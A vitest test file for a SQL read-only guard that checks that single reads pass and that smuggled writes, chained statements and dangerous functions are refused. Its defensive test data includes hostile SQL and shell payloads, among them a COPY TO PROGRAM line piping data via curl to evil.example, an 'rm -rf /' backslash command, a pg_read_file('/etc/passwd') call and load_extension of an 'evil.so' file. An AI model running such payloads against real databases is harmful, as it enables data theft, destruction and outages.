/**
 * The read guard (./guard.ts), a security proof: one read statement passes; a write smuggled in a CTE, `;`-chained
 * statements, `COPY … TO PROGRAM`, psql's backslash commands, sleeping and signalling functions and file access are
 * refused, and words inside literals and quoted names are not mistaken for statements.
 */
import { describe, expect, it } from 'vitest';
import { guardRead } from './guard.ts';

const passes = (sql: string, engine: 'sqlite' | 'postgres' = 'postgres') => {
  const result = guardRead(sql, engine);
  expect(result, sql).toMatchObject({ ok: true });
  return result.ok ? result.statement : '';
};
const refused = (sql: string, engine: 'sqlite' | 'postgres' = 'postgres') => {
  const result = guardRead(sql, engine);
  expect(result.ok, sql).toBe(false);
  return result.ok ? '' : result.reason;
};

describe('the read guard', () => {
  it('lets one read statement through, its trailing semicolon dropped', () => {
    expect(passes('SELECT id, email FROM users WHERE id = 2;')).toBe('SELECT id, email FROM users WHERE id = 2');
    passes("with recent as (select * from orders where placed > now() - interval '1 day') select count(*) from recent");
    passes('EXPLAIN SELECT * FROM users');
    passes('SHOW server_version');
    passes('TABLE users');
    // A `;` inside a literal: fine on SQLite; PostgreSQL refuses every `;` but a trailing one (review finding 1).
    passes('select \'drop table users; delete from x\' as text, "update" from t', 'sqlite');
    passes('select $$ insert into x $$, $tag$ , $tag$');
    passes('select 1 -- delete everything\n');
    passes('select /* drop /* nested */ table */ 1');
    passes('PRAGMA table_info(users)', 'sqlite');
    passes('select [delete] from t', 'sqlite');
  });

  it('refuses a write smuggled in a CTE or a SELECT … INTO', () => {
    expect(refused('WITH gone AS (DELETE FROM users RETURNING *) SELECT * FROM gone')).toMatch(/DELETE/);
    refused('with x as (update users set admin = true returning id) select * from x');
    refused('with x as (insert into audit values (1) returning 1) select 1', 'sqlite');
    refused('SELECT * INTO copy_of_users FROM users');
    refused('select * from users for update');
    refused("select nextval('orders_id_seq')");
  });

  it('refuses chained statements, whatever hides the second one', () => {
    expect(refused('select 1; drop table users')).toMatch(/One statement/);
    refused('select 1;\n-- ok\ndelete from users');
    refused("select 'a'; select 'b'");
    refused('select 1 /* unclosed comment');
    refused("select 'unclosed");
    refused('select $x$ unclosed');
  });

  it('refuses COPY, psql backslash commands and every other statement kind', () => {
    refused("COPY users TO PROGRAM 'curl -d @- evil.example'");
    refused('select 1 \\g |sh');
    refused('\\! rm -rf /');
    refused("select E'\\x41'");
    refused('DROP TABLE users');
    refused("ATTACH DATABASE '/etc/x.db' AS x", 'sqlite');
    refused('PRAGMA journal_mode = DELETE', 'sqlite');
    refused('PRAGMA writable_schema=1', 'sqlite');
    refused('SET default_transaction_read_only = off');
    refused('BEGIN; SELECT 1');
    refused('SHOW tables', 'sqlite');
    refused('');
    refused('   ;  ');
  });

  it('refuses sleeping, signalling, file access and other connections', () => {
    expect(refused('select pg_sleep(600)')).toMatch(/pg_sleep/);
    refused("select pg_sleep_for('1 hour')");
    refused('select pg_terminate_backend(pid) from pg_stat_activity');
    refused('select "pg_terminate_backend"(pid) from pg_stat_activity');
    refused('select pg_catalog.pg_sleep /* gap */ (5)');
    refused("select pg_read_file('/etc/passwd')");
    refused("select lo_export(1, '/tmp/x')");
    refused("select * from dblink('host=x', 'delete from users') as t(a int)");
    refused("select set_config('default_transaction_read_only', 'off', false)");
    refused("select query_to_xml('delete from users', true, true, '')");
    refused("select load_extension('/tmp/evil.so')", 'sqlite');
    refused("select writefile('/tmp/x', 'y')", 'sqlite');
    refused('select randomblob(1000000000)', 'sqlite');
    // A column that only shares a name with a function is fine.
    passes('select pg_sleep from t');
  });

  it('refuses a query too long or holding a NUL', () => {
    refused(`select '${'x'.repeat(20_001)}'`);
    refused('select 1\0');
  });
});
